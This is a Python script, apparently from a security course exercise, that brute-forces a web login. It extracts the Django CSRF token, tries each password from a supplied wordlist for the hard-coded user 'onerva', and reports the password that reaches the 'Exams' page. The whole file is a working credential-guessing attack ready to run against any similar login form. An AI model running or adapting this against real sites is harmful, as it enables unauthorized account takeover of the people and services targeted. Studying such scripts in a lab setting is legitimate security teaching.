import sys
import requests
import bs4 as bs

def extract_token(response):
	soup = bs.BeautifulSoup(response.text, 'html.parser')
	for i in soup.find_all('input'):
		if i.get('name') == 'csrfmiddlewaretoken':
			return i.get('value')
	return None

def isloggedin(response):
	soup = bs.BeautifulSoup(response.text, 'html.parser')
	return soup.title.text.startswith('Exams')


def test_password(address, candidates):
	login_address = address + "/login/"
	with requests.Session() as session:
		csrf_response = session.get(login_address)
		csrf_token = extract_token(csrf_response)
		for password in candidates:
			data = {
				'username': 'onerva',
				'password': password,
				'csrfmiddlewaretoken': csrf_token
			}
			response = session.post(login_address, data=data)
			if isloggedin(response):
				return password
	return None


def main(argv):
	address = sys.argv[1]
	fname = sys.argv[2]
	candidates = [p.strip() for p in open(fname)]
	print(test_password(address, candidates))

if __name__ == "__main__":
	if len(sys.argv) != 3:
		print('usage: python %s address filename' % sys.argv[0])
	else:
		main(sys.argv)
